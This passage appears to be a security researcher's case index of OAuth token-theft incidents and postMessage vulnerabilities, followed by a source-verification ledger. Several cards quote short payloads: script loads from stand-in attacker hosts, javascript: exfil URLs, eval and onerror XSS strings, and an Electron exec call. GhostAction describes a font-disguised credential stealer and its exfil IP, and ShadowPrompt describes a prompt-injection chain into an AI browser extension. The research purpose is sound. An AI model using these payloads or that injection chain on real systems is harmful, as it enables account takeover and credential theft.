- **What remains unread:** Salesforce 19 Nov advisory; Gainsight 2 Jan 2026 investigation summary; how the 285 tokens were first obtained.

### E3. Grammarly / Vidio / Bukalapak — Salt Labs pass-the-token, Oct 2023

- **Title:** Salt Security Discovers Lack of Token Verification Flaw in OAuth Implementations
- **Researcher:** Salt Labs (individual not named in the snippet)
- **Year:** 2023 (24 Oct 2023)
- **Source URL:** https://salt.security/press-releases/salt-security-discovers-lack-of-token-verification-flaw-in-oauth-implementations-likely-impacting-1000s-of-websites-and-exposing-users-to-credential-leakage-and-account-takeover
- **Flow:** Log in via Facebook on Site A, take that site's `access_token`, present it to Site B (Grammarly/Vidio/Bukalapak) as if it were B's token → B never verifies the token's `app_id`/audience → B logs the attacker in as the victim.
- **Credential location:** Facebook `access_token` (bearer, cross-app).
- **Gadget:** Token-verification step missing; an attacker token from another app accepted.
- **Missing validation:** No `app_id` / audience check on `access_token` at `/me` (or equivalent).
- **PKCE/state verdict:** N/A — not a code-flow flaw; token-trust flaw.
- **PATTERN:** "Verify the token belongs to *your* app" — the classic Facebook `/me` app_id check. Same root cause as the 2019 Facebook $55k case (A3) and the same family as D1 (trusting a claim without checking who it was issued to).
- **Verification status:** PARTLY VERIFIED — Salt press-release summary only; full technical blog not opened. "Near a billion accounts" cumulative claim is Salt's, not independently verified.
- **What remains unread:** Full Salt blog, per-site exchange endpoints, whether PKCE/state existed.

### E4. Klue — legacy credential → 195 orgs, Jun 2026 (date conflict flagged)

- **Title:** One Credential, 195 Breached Companies: The Klue OAuth Attack
- **Researcher:** Not stated (extortion group "Icarus" per Beri/Aiyu summaries)
- **Year:** **CONFLICT: 2026** (Beri: 11 Jun 2026 intrusion, disclosure 15 Jun) **vs 2025** (Aiyu: 12 Jun 2025) — **do not cite a year without resolving; likely 2026 per the CSA Labs note ("June 2026") and Beri, but UNVERIFIED**
- **Source URL:** https://www.beri.net/article/klue-oauth-breach-195-companies-salesforce-supply-chain-saas-integration-security-2026
- **Flow:** A 2022 prototype-integration credential never revoked → the attacker uses it to penetrate Klue integration infra → pushes a code update harvesting stored OAuth tokens (Salesforce, Gong, HubSpot, SharePoint, Zoom, Chorus, Clari, Google Drive, Slack) → automated Python REST queries across ~195 customer Salesforce envs, up to 24h per target → a second group compromises Icarus's own server and launches independent extortion.
- **Credential location:** Dormant 2022 credential → stored customer OAuth tokens.
- **Gadget:** Malicious code update to integration infra (token-harvesting backdoor).
- **Missing validation:** Credential lifecycle (prototype creds never revoked); token-store protection.
- **PKCE/state verdict:** N/A.
- **PATTERN:** Third in the Drift→Gainsight→Klue sequence (CSA Labs): **the same playbook, 12 months, no industry adaptation.** Victims named: Huntress, Recorded Future, HackerOne, Tanium, Jamf, LastPass, Snyk, OneTrust, Gong, Sprout Social, Insurity.
- **Verification status:** UNVERIFIED from primary — Beri/Aiyu/CSA secondary summaries only; Klue's own disclosure not opened. Scale "195" vs "~200" varies by source.
- **What remains unread:** Klue customer disclosure; primary date confirmation (2025 vs 2026); Icarus extortion detail.

### E5. GitHub — Heroku / Travis CI OAuth token theft, Apr 2022 (supply-chain archetype)

- **Title:** GitHub Heroku Travis CI OAuth Token Breach
- **Researcher:** GitHub Security (disclosure); Heroku disclosure May 2022
- **Year:** 2022 (anomalous activity 9 Apr; npm infra access 12 Apr; public disclosure 15 Apr 2022)
- **Source URL:** https://safeguard.sh/resources/blog/github-oauth-token-theft-heroku-travis-ci
- **Flow:** The attacker compromises Heroku internal systems (machine-account OAuth token → database holding customer GitHub OAuth tokens) + Travis CI → extracts tokens with `repo` scope → lists/downloads private repos of dozens/~100 orgs → AWS keys in npm's private repos → npm S3 / package metadata access; ~109k private manifest-tokens + metadata downloaded per one secondary (hmmnm.com) — **that figure is secondary-only**.
- **Credential location:** Stored Heroku/Travis GitHub OAuth user tokens; then AWS keys in private repos.
- **Gadget:** Standing `repo`-scope integration tokens; read-only API use (hard to detect — no mutation).
- **Missing validation:** N/A protocol-side; vendor token-store + scope hygiene.
- **PKCE/state verdict:** N/A.
- **PATTERN:** The template for Drift/Gainsight/Klue: **third-party integration tokens are production secrets with org-wide blast radius.** Response template: revoke integration tokens, rotate, rolling disclosure.
- **Verification status:** PARTLY VERIFIED — Safeguard/DoControl secondaries summarising GitHub's disclosure; GitHub's own blog not opened.
- **What remains unread:** GitHub's 4-part disclosure; Heroku May 2022 root-cause note.

### E6. GhostAction — GitHub OAuth device-code phishing, 2025–2026

- **Title:** GhostAction Attackers Plant Credential Stealer Disguised as Font in 94 GitHub Repositories
- **Researcher:** GitGuardian (Sep 2025 wave); OpenSourceMalware (Oct 2026 wave)
- **Year:** 2025–2026 (first reported Sep 2025: 3,325 secrets from 817 repos; Oct 2026 escalation)
- **Source URL:** https://thehackernews.com/2026/10/ghostaction-attackers-plant-credential.html
- **Flow:** Spoofed GitHub security alert from `my-github[.]com` (registered 9 Oct 2026) → reverse-proxy phishing harvests password + 2FA → JS silently authorizes a GitHub OAuth **device flow** (`repo`, `workflow`, `read:org`) → automated commits inject secret-harvesting GitHub Actions workflows → exfil to `193.32.204[.]199` → GitHub blocks workflow execution 9 Oct → pivot (≤6 days): `.vscode/tasks.json` (`folderOpen`, labelled `eslint-check`) runs a fake font `public/fonts/fa-solid-400.woff2` (Node stealer: AWS/npm/PyPI/SSH/K8s/Claude/Gemini keys, 5-min cron, HTTP :8080). Scale growth: 94 repos / 66 owners → 1,230 repos / 391 accounts (26 Oct) → 72,000+ commits to 22,964 repos 13–21 Oct (GitGuardian, via THN update).
- **Credential location:** OAuth device-flow `access_token` (repo/workflow/read:org) → CI secrets → workstation credentials.
- **Gadget:** Device-code flow auto-authorization JS (`/login/device` form auto-submit); VS Code task auto-run.
- **Missing validation:** Device-flow user-code binding is the *user's* approval — phishing defeats it by completing the flow for the victim in-session; no step in the flow distinguishes proxy from user.
- **PKCE/state verdict:** N/A — device flow, not authorize-code PKCE.
- **PATTERN:** **OAuth phishing moved from "steal password" to "complete the OAuth grant for the victim."** And: when the platform blocks stage 1, the campaign pivots to the developer's machine — supply chain is now endpoint + repo.
- **Verification status:** VERIFIED from The Hacker News + Whisper/Mallory summaries (scale figures vary by date/snapshot — 94 is the Oct-19 font-stage count, not the campaign total). Primary GitGuardian/OpenSourceMalware reports not opened.
- **What remains unread:** GitGuardian Sep 2025 report; OpenSourceMalware Oct 2026 report; GitHub's blocking statement.

### E7. Booking.com — Salt Labs, 3-gap OAuth ATO

- Covered in full in `harvest-oauth-bypasses.md` §1. Harvest 3 note (3G):
  verified from the Salt press release + InfoSecurity/Dark Reading/Nordic APIs
  summaries. No evidence of wild exploitation; Booking.com said swiftly
  remediated, no compromise found.
- **PATTERN:** Exact-match `redirect_uri` is necessary but not sufficient: an
  open redirect *on the registered host* is a second hop the IdP cannot see.
  Audit `state`/`next`/`result_uri` as redirect sinks.
- **What remains unread:** Salt's full technical blog (linked as "first blog
  post" in the Expo article, URL not returned verbatim); exact `state` JSON
  schema / mobile `result_uri` parameter name.

---

## Section F — Counts, verification ledger, what remains unread

### Counts (this file, first write — 3E and 3H still pending)

- **Case cards:** 65 total — §A 12, §B 12, §C 14, §D 20, §E 7.
- Of these, 7 are cross-references to cases already covered in full in
  `harvest-oauth-bypasses.md` (A3, A5, B1, B2, B11, D6, E7) and 1 is an
  explicit negative example (C12, ChatGPT MathLive — not an OAuth leak).
  **New substantive case cards: 57.**
- **Read end to end (primary source, full text): 9** — A1 Detectify Dirty
  Dance (1,330 lines, parent), A7 Zoom (672 lines), C2 Obsidian Square/Wix
  (395 lines), C4 Anmol race condition (200 lines), C6 Expo CVE-2023-28131
  (251 lines + tail), E1 GTIG Drift (231 lines), D1 Descope nOAuth, D4
  Truffle domain re-registration, D14 Langfuse CVE-2025-65107 advisory
  (mechanism not recorded in 3F's report — needs re-read).
- **Read end to end (secondary / summary source, full text): 8** — Semrush
  #314814 CyberSIXT summary (66 lines), Facebook Baikar Medium/RDIntel
  secondary (93 lines), Semrush #861940 summary (39 lines), Sammouda 2022
  summary (129 lines), Zamini 2026 (159 lines), Firefox Bugzilla 2017775
  (171 lines), Sammouda fbevents.js writeup (218 lines), Detectify gadgets
  2a/2b + 1/3/4 (full).
- **Read in part:** A2 (Reddit, read-part/index), A6 (Slack, 345/352 lines),
  B3–B4 (DEV.to matrix, read-part), C13/C14 (Salt "Registered Is Not
  Trusted", read-part), C10 (Basecamp, read-part), D18 (RFC 9700, lines
  0–388 of 3,147), A10 (Sammouda Math.random, read-part), B6 (Twitter
  #131202, read-part), C7 (PlayStation #835437, read-part), C11 (CMS token
  oracle, read-part), C12 (MathLive, read-part).
- **Index-only / snippet-only / unverified:** A12 (GitLab), B6 (Twitter
  #112614), B7 (LINE #3423013 — mechanism corroborated, bounty/year
  conflicted), B10 ($15k open-redirect 2026 — anonymous), C8 (Mail.ru
  #875938), C9 (TikTok Pixel #1598749), C13 (MCP issuer confusion), D2
  (CVE-2025-55241), D3 (Storm-0558), D5 (Apple $100k), D7 (Oculus $44,250),
  D8 (SAML XSW 2012), D9 (Duo comment injection), D10 (ruby-saml
  CVE-2025-25291/25292), D11 (Fragile Lock — 429), D12 (Golden SAML), D13
  (JWT alg confusion / fast-jwt), D15 (fastapi-users CVE-2025-68481), D16
  (better-auth CVE-2026-53516), D17 (OAuth mix-up), D19 (refresh-token reuse
  detection — standard mechanism, no case), D20 (SAML signature-optional —
  pattern-level), E4 (Klue — secondary-only, year conflict 2025 vs 2026).
- **Disputed — cite as disputed, not established:** A11 Firefox Bugzilla
  2017775 (closed DUPLICATE, sec-bounty-, disputed reproduction); B7 LINE
  year/bounty conflict; E4 Klue year conflict; A10 Sammouda $62,500 vs
  $66,000 (one case or two — unresolved).
- **Bounties that are secondary/title-only and must not be cited as
  primary-verified:** Reddit $10,000, Facebook $55,000, Uber $7,500, pixiv
  $2,000, GSA $750, Anmol $8,500 (title only), LINE $1,000, open-redirect
  $15,000 (anonymous), Apple $100,000, Oculus $44,250, Sammouda $44,625 /
  $32,500 / $62,500 / $66,000, Zoom $15,000, Slack $3,000.

### What remains unread (queued re-reads)

1. HackerOne primary pages: #1567186, #821896, #826394, #835437, #314814,
   #1861974, #665651, #405100, #3423013, #3723458, #202781, #1327742,
   #905607, #112614, #131202, #875938, #1598749, #3955956, #2575.
2. Original writeups: Baikar (Facebook), Sammouda original blogs (2022 +
   Math.random/window.name), Salt Labs full technical blogs (Booking.com,
   Grammarly pass-the-token, "Registered Is Not Trusted"), Expo advisory at
   blog.expo.dev, Obsidian Vimeo PoCs, Klue customer disclosure, GitHub's
   4-part Heroku/Travis disclosure + Heroku root-cause note, GitGuardian Sep
   2025 + OpenSourceMalware Oct 2026 GhostAction reports, GitHub blocking
   statement, Salesloft advisory, Mandiant GitHub→AWS pivot detail,
   Cloudflare incident report, Salesforce 19 Nov advisory, Gainsight 2 Jan
   2026 summary, Descope demo video, Semperis TROOPERS25 slides, Truffle
   remediation guidance, Langfuse CVE-2025-65107 mechanism re-read.
3. Standards/spec full texts: RFC 9700 full text (3,147 lines), OAuth 2.1
   draft-15, WMRM spec, Fragile Lock paper (429 on last attempt).
4. Advisories: GHSA-4pc9 / GHSA-qgp8 (workers-oauth-provider), GHSA-2pq4
   (Logto), CVE-2026-53518 fix versions, ruby-saml CVE-2025-25291/25292,
   fastapi-users CVE-2025-68481, better-auth CVE-2026-53516, CVE-2025-55241,
   CVE-2024-21632.
5. GitLab postMessage case (index-only — needs a fresh search pass).
6. 3E (general postMessage beyond OAuth) and 3H (taint/AST/runtime tools)
   reports — pending at first write; their cases/patterns will be appended
   here and synthesised into `pattern-catalogue.md`.

---

## Section G — General postMessage beyond OAuth (3E)

Full detail lives in 3E's own file: `~/workspace/postmessage-harvest-3e.md`
(30 cases, 400 lines, each with Title | Researcher | Year | Source URL |
Flow | Data location | Gadget/sink | Missing validation | PATTERN |
Verification status | What remains unread). The cards below are condensed
cross-references so this file stays the single case index; do not treat a
condensed card as a substitute for the full entry when citing a case.

### G1. Slack token theft — Frans Rosén, 2017 ($3,000)

- **Source URL:** https://labs.detectify.com/writeups/hacking-slack-using-postmessage-and-websocket-reconnect-to-steal-your-precious-token/
- **Flow:** Attacker page opens slack.com/call/me, posts `reconnect_url` + `goodbye`; Slack reconnects its WebSocket to the attacker's WS, leaking the `xoxs` token in the WS init query.
- **Data:** `event.data.message_type` / `msg.type=reconnect_url`, `msg.url`.
- **Gadget:** `TS.ms.setReconnectUrl(url)` (transport switch, not innerHTML).
- **Missing validation:** No `evt.origin` / `evt.source` check; fix added `verifyOriginUrl`, plus a separate empty-origin bypass was reported.
- **PATTERN:** No-origin listener + privileged internal function; a token in a URL param leaks when the transport is redirected. Same case as A6 (different angle — transport redirect vs reconnect_url).
- **Verification status:** VERIFIED — read-full. Bounty $3,000, fixed in 5h (per article).
- **What remains unread:** HackerOne report, Reddit bypass comment.

### G2. AddThis, postMessage XSS on a million sites — Mathias Karlsson, 2016

- **Source URL:** https://labs.detectify.com/writeups/postmessage-xss-on-a-million-sites/
- **Flow:** Iframe any AddThis page, post `at-share-bookmarklet://ATTACKERHOST/xss.js` `'*'` → `<script src=//ATTACKERHOST/xss.js>` in `<head>`.
- **Data:** `event.data` string. **Gadget:** `document.createElement('script')`, `scriptTag.src`.
- **Missing validation:** No origin check except HTTP/HTTPS.
- **PATTERN:** Third-party widget = million-site blast radius; string→script-src is DOM XSS.
- **Verification status:** VERIFIED — read-full.
- **What remains unread:** Companion 'pitfalls' post.

### G3. Hunting HTML5 postMessage Vulnerabilities — AppCheck/Sec-1, 2016

- **Source URL:** https://appcheck-ng.com/hunting-html-5-postmessage-vulnerabilities/
- **Flow:** PMHook capture/replay methodology; case studies Adobe, Apple iCloud, YouTube — XSS + info disclosure, Fortune 500 / Alexa Top 10.
- **Data/gadget:** In the PDF, not on the landing page.
- **Missing validation:** Insecure implementations, often via third-party libraries.
- **PATTERN:** postMessage is a proxy-invisible tainted source; third-party code can undermine a secure app.
- **Verification status:** PARTLY VERIFIED — landing page full; PDF not opened.
- **What remains unread:** Full PDF, sample code, iCloud/YouTube PoCs.

### G4. SAP Hybris CVE-2018-2505 — AppCheck, 2018/2019

- **Source URL:** https://appcheck-ng.com/sap-hybric-vulnerability-cve-2018-2505/
- **Flow:** Attacker site opens a Hybris window, posts `{eventName:'smarteditBootstrap', resources:{js:['//evil/payload.js']}}` → `injectJS` loads it.
- **Data:** `t.data.resources.js[]`, `gatewayId`, `eventId='bundle'`. **Gadget:** `injectJS`/`injectCSS`.
- **Missing validation:** Any origin accepted; only gatewayId/eventId checked.
- **PATTERN:** Type/gateway-ID check ≠ origin validation; a bundle loader is a script-injection sink.
- **Verification status:** VERIFIED — read-full.
- **What remains unread:** SAP wiki acknowledgement.

### G5. xdLocalStorage — GrimHacker, 2020 (CVEs 2015/2020)

- **Source URL:** https://grimhacker.com/2020/04/02/exploiting-xdlocalstorage-localstorage-and-postmessage/
- **Flow:** Iframe a 'magical iframe', post `{namespace:'cross-domain-local-message', action:'set', key, value}` to read/write its localStorage; or race the client `receiveMessage` with a forged `requestId`.
- **Data:** JSON namespace/id/action/key/value. **Gadget:** localStorage get/set/clear + client `applyCallback`.
- **Missing validation:** No origin validation either side; `'*'` on all sends. CVEs 2015-9544, 2015-9545, 2020-11610, 2020-11611.
- **PATTERN:** Namespace string ≠ authentication; wildcard sender + no-origin receiver = cross-domain storage read/write.
- **Verification status:** PARTLY VERIFIED — read-part (lines 0–720 of 777).
- **What remains unread:** Lines 719–777, PMHook page.

### G6. ChatGPT / MathLive takeover — Parameter Labs, 2026 ($5,000)

- **Source URL:** https://simonwillison.net/2026/Oct/31/how-we-took-over-chatgpt-accounts/ (summary; Parameter original URL not verified)
- **Flow:** Shared conversation with a graph (loads the MathLive keyboard listener) + sandboxed HTML Preview; preview posts `update-setting` with `layouts[].markup` HTML, then `show` → `keyboardContainer.innerHTML` → unsandboxed `<iframe srcdoc>` (inherits chatgpt.com) → YouTube oEmbed JSONP runs JS (CSP bypass) → token from `#client-bootstrap` → `/backend-api/conversations` exfil via image.
- **Data:** `update-setting`/`show`, `layouts[].markup`. **Gadget:** `innerHTML` via a `createHTML` identity wrapper; srcdoc iframe; YouTube oEmbed.
- **Missing validation:** The MathLive listener never checked origin.
- **PATTERN:** The sandbox held, the bridge did not — a library listener + innerHTML + srcdoc inheritance + CSP allowlist compose to ATO. Same shape as G30 (NitroIDE) in miniature.
- **Verification status:** PARTLY VERIFIED — Simon summary read-full; Parameter original not opened. Bounty $5,000, reported 18 Oct, fixed 26 Oct 2026 (per summaries).
- **What remains unread:** Parameter original, exact listener code. See also C12 (listed there as not an OAuth-credential leak — this entry is the postMessage/DOM-XSS angle, not the OAuth angle).

### G7. feeder175.html ATO→RCE, site.redacted — Mustafa Sanlı (Synack), 2026

- **Source URL:** https://www.synack.com/exploits-explained/postmessage-account-takeover-rce/
- **Flow:** `window.open()` an unauthenticated retired page; on load `postDataToMainApp()` serialises all `localStorage` and posts it to `window.opener` with `'*'`; the attacker replays the token → Admin Console → Remote Diagnostics runs commands as root.
- **Data:** `{eventName:'externalStorageData', method:'sendStorageData', data:{localStorageData}}`.
- **Gadget:** `window.opener.postMessage(..., '*')`; token-in-localStorage; admin Remote Diagnostics.
- **Missing validation:** No opener/origin check; wildcard; page unauthenticated.
- **PATTERN:** Sender-side wildcard alone leaks session material; dead pages are the leak (cf. P-10 legacy/retired relay in `writeups-1.md`).
- **Verification status:** VERIFIED — read-full.
- **What remains unread:** None (vendor redacted by design).

### G8. Unsigned Messages, SaaS hub — trace37 labs, 2026

- **Source URL:** https://labs.trace37.com/blog/unsigned-messages-postmessage-xss/
- **Flow:** Guest posts a link in a shared channel; the victim opens the attacker page → posts `{kind:'action-complete', followUpUrl:'javascript:void(fetch(...))'}`; the hub renders a notification `<a href=followUpUrl>`; click → JS on the hub → `/internal/api/identity` + GraphQL + `document.cookie` (CSRF) exfil.
- **Data:** `kind`, `followUpUrl`, `itemId`. **Gadget:** `javascript:` href (no scheme check); same-origin gateway/GraphQL pivot.
- **Missing validation:** `kind` allowlisted, origin not checked; page frameable (enforced CSP blank, `frame-ancestors 'none'` report-only, no XFO).
- **PATTERN:** Validating WHAT (kind) ≠ WHO (origin); a `javascript:` href is a DOM XSS sink without innerHTML.
- **Verification status:** PARTLY VERIFIED — read-part (lines 0–534 of 646).
- **What remains unread:** Lines 534–646; vendor/bounty undisclosed (identifiers altered per author note).

### G9. CVE-2026-41238, DOMPurify prototype-pollution gadget — trace37 labs, 2026

- **Source URL:** https://labs.trace37.com/blog/dompurify-pp-ceh-bypass/
- **Flow:** Pollute `Object.prototype` with RegExp values (needs a type-preserving PP primitive — e.g. a postMessage handler with a vulnerable deep-merge); `DOMPurify.sanitize()` default config does `CUSTOM_ELEMENT_HANDLING = cfg.CUSTOM_ELEMENT_HANDLING || {}` — `{}` inherits the polluted `tagNameCheck`/`attributeNameCheck=/.*/` → all custom elements + event handlers pass, e.g. `<x-evil onfocus=…>`.
- **Data:** `Object.prototype.tagNameCheck`/`attributeNameCheck`. **Gadget:** `_parseConfig` line 590 `|| {}`; the sanitizer as gadget.
- **Missing validation:** The fallback object inherits the polluted prototype instead of `Object.create(null)`.
- **PATTERN:** PP needs a gadget; a sanitizer can BE the gadget; postMessage deep-merge is explicitly named as a type-preserving PP source (strings alone cannot reach this).
- **Verification status:** PARTLY VERIFIED — read-part (lines 0–347 of 953). DOMPurify 3.0.1–3.3.3, patch 3.4.0, CVSS 7.1 (per article).
- **What remains unread:** Lines 347–953, independent CVE verification.

### G10. DOM Invader cross-domain credential theft — Gareth Heyes (PortSwigger), 2022

- **Source URL:** https://PORTSWIGGER.NET/research/detecting-web-message-misconfigurations-for-cross-domain-credential-theft
- **Flow:** DOM Invader flags messages containing URL data (e.g. `?secret=supersecret`) sent to a different origin; the attacker iframes that URL and reads the secret with their own listener.
- **Data:** Message data containing URL/`secret`. **Gadget:** Wildcard/cross-origin sender leaking URL tokens.
- **Missing validation:** Sender does not restrict `targetOrigin`.
- **PATTERN:** Leak direction matters — a correct listener can still be the victim of a broadcasting sender.
- **Verification status:** VERIFIED — read-full.
- **What remains unread:** Labs test case (not run, per task).

### G11. Finding client-side prototype pollution with DOM Invader — Gareth Heyes, 2022

- **Source URL:** https://Portswigger.net/blog/finding-client-side-prototype-pollution-with-dom-invader
- **Flow:** DOM Invader PP option tests query/hash + JSON objects sent via web message as PP sources; 'Scan for gadgets' finds e.g. gadget `html` → innerHTML; the Exploit button combines source+gadget.
- **Data:** Query/hash, postMessage JSON, `__proto__` keys. **Gadget:** `if(myObject.html) el.innerHTML=myObject.html` (inherited).
- **Missing validation:** Merge/parser doesn't sanitise `__proto__`; the gadget assumes the property is 'not user controlled'.
- **PATTERN:** PP = source + gadget; postMessage JSON is a first-class PP source. Real CSPP found on 'a well known car manufacturer, a well known game site, a major Wordpress domain' (names not given).
- **Verification status:** VERIFIED — read-full.
- **What remains unread:** CSPP labs / Gin & Juice Shop (not run).

### G12. Controlling the web message source (Academy) — PortSwigger

- **Source URL:** https://portswigger.net/web-security/dom-based/controlling-the-web-message-source
- **Flow:** `<iframe src='//vulnerable-website' onload="this.contentWindow.postMessage('print()','*')">` → `eval(e.data)`.
- **Data:** `event.data`. **Gadget:** `eval()`.
- **Missing validation:** No check; `indexOf('normal-website.com')` bypassed by `www.normal-website.com.evil.net`; `endsWith('normal-website.com')` bypassed by `www.malicious-websitenormal-website.com`.
- **PATTERN:** Canonical bypass table — indexOf/startsWith/endsWith are substring checks, not origin checks.
- **Verification status:** VERIFIED — read-full.
- **What remains unread:** Academy labs (not run).

### G13. Exploiting PostMessage vulnerabilities: a complete guide — Ayoub (Intigriti), 2026

- **Source URL:** https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-postmessage-vulnerabilities.pdf
- **Flow:** (a) no-origin OAuth callback `{type:'oauth_callback', token, return_url:'javascript:alert(document.domain)'}` → `location.href`; (b) unanchored regex `/^https:\/\/payments\.example\.com/` (no `$`) passes `payments.example.com.intigriti.io`, `redirect_url` javascript:…; (c) wildcard sender posts an OAuth token, the attacker listener harvests it.
- **Data:** `type`/`token`/`return_url`/`redirect_url`. **Gadget:** `location.href` javascript: URI; token disclosure.
- **Missing validation:** No validation / unanchored regex / wildcard.
- **PATTERN:** Three canonical shapes in one guide; missing origin alone is 'rarely report-worthy' without chained impact, per the author.
- **Verification status:** VERIFIED — read-full (PDF extraction garbled in places).
- **What remains unread:** HTML version.

### G14. postMessage Braindump — Justin Rhynorater

- **Source URL:** https://rhynorater.github.io/postMessage-Braindump
- **Flow:** Two messages — `{"action":"SET_ATTRIBUTE","attr":"onfocus","value":"alert(1)"}` then `{"action":"SET_FOCUS"}` → `setAttribute` + `focus()` = XSS.
- **Data:** JSON action/attr/value. **Gadget:** `setAttribute()` with an attacker-controlled attribute name + `focus()` trigger.
- **Missing validation:** No origin check in the example; regex errors: unescaped `.` (`/^www.google.com$/` passes `wwwRgoogle.com`), missing `$` (`/^www\.google\.com/` passes `www.google.com.poc.rhynorater.com`).
- **PATTERN:** Listeners are browser APIs — enumerate them like REST endpoints; multi-message arming/firing; regex needs escaped dots AND `$`.
- **Verification status:** VERIFIED — read-full.
- **What remains unread:** None.

### G15. Detecting postMessage interfaces — Sjoerd Langkemper, 2018

- **Source URL:** https://www.sjoerdlangkemper.nl/2018/05/09/attacking-postmessage-interfaces/
- **Flow:** Detection only — DevTools Sources → Global Listeners → message; MessPostage extension (red icon when messaging detected).
- **Data/gadget:** n/a.
- **PATTERN:** postMessage is a hidden API surface; audit must explicitly enumerate listeners. A handler that never fires in normal use is still reachable (cf. FrogPost "zombie handlers", 3H §8).
- **Verification status:** VERIFIED — read-full.
- **What remains unread:** MessPostage repo.

### G16. FancyTracker + FrogPost — Undercode Testing (André Baptista, Lidor Ben Shitrit), 2025

- **Source URL:** https://undercodetesting.com/unmasking-postmessage-vulnerabilities-your-ultimate-guide-to-fancytracker-and-frogpost/
- **Flow:** FancyTracker (passive extension) logs source URL/targetOrigin/data; FrogPost (CLI) `frogpost.py -u <app> -f <iframe> -o allowed_origins_list.txt` fuzzes with payloads + origin spoofing; then an attacker page does `window.open()` + postMessage + listener exfil.
- **Data:** Observed postMessage data / origin list. **Gadget:** Generic.
- **Missing validation:** No validation, wildcard, flawed indexOf/endsWith.
- **PATTERN:** Passive recon before active fuzzing; origin bypass is a domain-registration exercise. Note: the article claims `endsWith('.example.com')` is bypassed by `evilexample.com` — that example is imprecise (a leading-dot endsWith would not match it); treat as the article's claim, not verified.
- **Verification status:** VERIFIED — read-full.
- **What remains unread:** FrogPost GitHub (https://github.com/thisis0xczar/FrogPost/ — not opened); FancyTracker links were shortened lnkd.in, not resolved. See also 3H §8–§9 (FrogPost README read in full there; FancyTracker primary source still not found).

### G17. Posta / PMHook / MessPostage tool survey — 2016/2018

- **Source URL:** https://cyb3rlant3rn.medium.com/postmessage-security-testing-6dddc200bf2c ; https://grimhacker.com/2020/04/02/exploiting-xdlocalstorage-localstorage-and-postmessage/
- **Flow:** Posta (Chrome ext.): track/explore/exploit postMessage, replay messages between windows. PMHook (TamperMonkey): wraps `EventTarget.addEventListener` at load, logs handlers + received messages. MessPostage: red toolbar icon on messaging.
- **Data:** All observed postMessage traffic. **Gadget:** n/a (tooling).
- **PATTERN:** Three postures — passive indicator, passive logger, active replay; replay turns a logged message into a PoC.
- **Verification status:** PARTLY VERIFIED — secondary descriptions only; originals not opened.
- **What remains unread:** Original Posta page, pmhook.appcheck-ng.com, MessPostage repo. See also 3H §10–§12 (Posta README read in full there; PMHook primary repo still not found).

### G18. ShadowPrompt, Claude Chrome extension — Oren Yomtov (Koi Security), 2025–2026

- **Source URL:** https://cybersecuritynews.com/claude-chrome-extension-0-click-vulnerability/amp/ (secondary; Koi original not opened)
- **Flow:** Attacker page embeds an old Arkose CAPTCHA component in a hidden iframe on `a-cdn.claude.ai`; postMessage HTML (e.g. `<img src=x onerror=…>`) — the component accepts any parent origin and renders `stringTable` via `dangerouslySetInnerHTML` → JS on `a-cdn.claude.ai` → `chrome.runtime.sendMessage()` `onboarding_task {prompt}` → the extension accepted any `*.claude.ai` (wildcard) instead of exact `https://claude.ai` → the prompt executed as user-typed.
- **Data:** postMessage `stringTable` HTML; `onboarding_task.prompt`. **Gadget:** `dangerouslySetInnerHTML`; the extension handler as a command sink (prompt injection).
- **Missing validation:** (1) Arkose no origin check; (2) extension wildcard `*.claude.ai`.
- **PATTERN:** Wildcard subdomain trust + third-party component on a trusted subdomain — an 'exact' wildcard check still fails; the trust boundary must be exact-origin.
- **Verification status:** PARTLY VERIFIED — secondaries only. Fix: extension v1.0.41 (15 Jan 2026), Arkose 19 Feb 2026 (per secondaries).
- **What remains unread:** Koi original, HackerOne report, Arkose code.

### G19. VS Code webview postMessage RCE — researcher unnamed in mirror, 2022

- **Source URL:** https://freshrss.hurayraiit.com/i/?a=normal&search=userdate%3A2026-07-21%2F+%23research&sort=lastUserModified&order=ASC (aggregator mirror only; original URL not verified)
- **Flow:** Victim opens malicious markdown (Restricted Mode); a font-src CSS leak reveals the `vscode-webview://` extension ID; the attacker iframes `vscode-webview://ID/index.html?…&parentOrigin=https://pwn.af` — the handler checks `e.origin !== parentOrigin`, but `parentOrigin` is an attacker-controlled query param, so it passes; then `postMessage({channel:'content',args:{contents:'<img src=x onerror=alert(origin) />',options:{allowScripts:true}}},'*')` → XSS in the webview → `vscode-file://` (nodeIntegration) → RCE.
- **Data:** `{channel:'content', args:{contents, options:{allowScripts}}}`. **Gadget:** Webview content channel; `vscode-file` Node integration.
- **Missing validation:** The expected origin is taken from a URL query string — a self-referential check.
- **PATTERN:** Never take the 'expected origin' from attacker-controllable input (same shape as C7 PlayStation `targetOrigin`-from-URL and D13 attacker-chosen `alg`).
- **Verification status:** UNVERIFIED — index-only (mirror).
- **What remains unread:** Original article, researcher, fix/CVE — NOT FOUND.

### G20. Electron XSS→RCE, Notable / Discord CVE-2020-15174 — SecureLayer7, 2022 (CVE 2020)

- **Source URL:** https://blog.securelayer7.net/electron-app-security-risks/
- **Flow:** Notable: XSS in a `.md` file (`<img onerror>`) in a renderer with `nodeIntegration:true` → `require('child_process').exec('calc')` → RCE; Discord CVE-2020-15174 cited as the same shape.
- **Data:** Markdown content. **Gadget:** `require('child_process')`.
- **Missing validation:** `nodeIntegration:true` + untrusted content in a privileged renderer.
- **PATTERN:** In Electron any XSS (including postMessage-fed HTML) escalates to RCE when the renderer has Node access.
- **Verification status:** UNVERIFIED — index-only (snippet only).
- **What remains unread:** Full article; whether any postMessage listener was involved — NOT established.

### G21. Web3Modal iframe cross-origin bugs — Chainscore Labs

- **Source URL:** https://chainscorelabs.com/protocol/walletconnect-and-caip-standards/incidents-and-security-advisories/cross-origin-communication-bugs-in-web3modal-iframe-integrations
- **Flow:** A malicious parent bypasses postMessage origin checks and interacts with a secure key-management iframe.
- **Data:** dapp↔wallet iframe postMessages. **Gadget:** Wallet iframe key-management/signing.
- **Missing validation:** Insufficient origin validation in the iframe.
- **PATTERN:** Wallet iframes are high-value postMessage targets; the iframe must allowlist the parent.
- **Verification status:** UNVERIFIED — index-only.
- **What remains unread:** Full article, affected versions, CVE/bounty.

### G22. DangerNeighbor — academic (authors/year not verified)

- **Source URL:** https://www.sciencedirect.com/science/article/abs/pii/S0167404818308484
- **Flow:** A malicious receiver inserted into the hosting page (malicious third-party script or browser extension) eavesdrops postMessage; case study on OAuth tokens — 39.61% of Facebook-OAuth sites and 23.38% of Google-OAuth sites 'may leak' (Alexa top 5000 + 1200 extensions).
- **Data:** Broadcast postMessage payloads including OAuth tokens. **Gadget:** Any in-page listener receives every message.
- **Missing validation:** postMessage is broadcast; no per-receiver authentication.
